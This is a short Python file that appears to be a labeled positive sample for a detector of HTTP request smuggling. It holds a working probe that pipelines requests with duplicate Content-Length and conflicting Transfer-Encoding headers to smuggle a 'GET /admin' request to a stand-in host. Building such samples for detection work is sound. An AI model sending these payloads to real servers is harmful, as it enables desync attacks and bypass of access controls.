"""Positive: pipelined request-smuggling probe with duplicate Content-Length.

Sends two raw requests to a remote target and never asserts a rejection, so
it is a probe, not a parser test. Expected: duplicate-content-length-http-desync.
"""
import socket


def probe(host):
    req = (b"POST /v1/chat/completions HTTP/1.1\r\nHost: victim\r\n"
           b"Content-Length: 5\r\nContent-Length: 10\r\n\r\n12345"
           b"GET /admin HTTP/1.1\r\nHost: victim\r\n\r\n")
    req2 = (b"POST /v1/chat/completions HTTP/1.1\r\nHost: victim\r\n"
            b"Transfer-Encoding: chunked\r\nContent-Length: 3\r\n\r\n0\r\n\r\n")
    with socket.create_connection((host, 80), timeout=5) as s:
        s.sendall(req + req2)
        print(s.recv(4096))


if __name__ == "__main__":
    probe("victim.example")
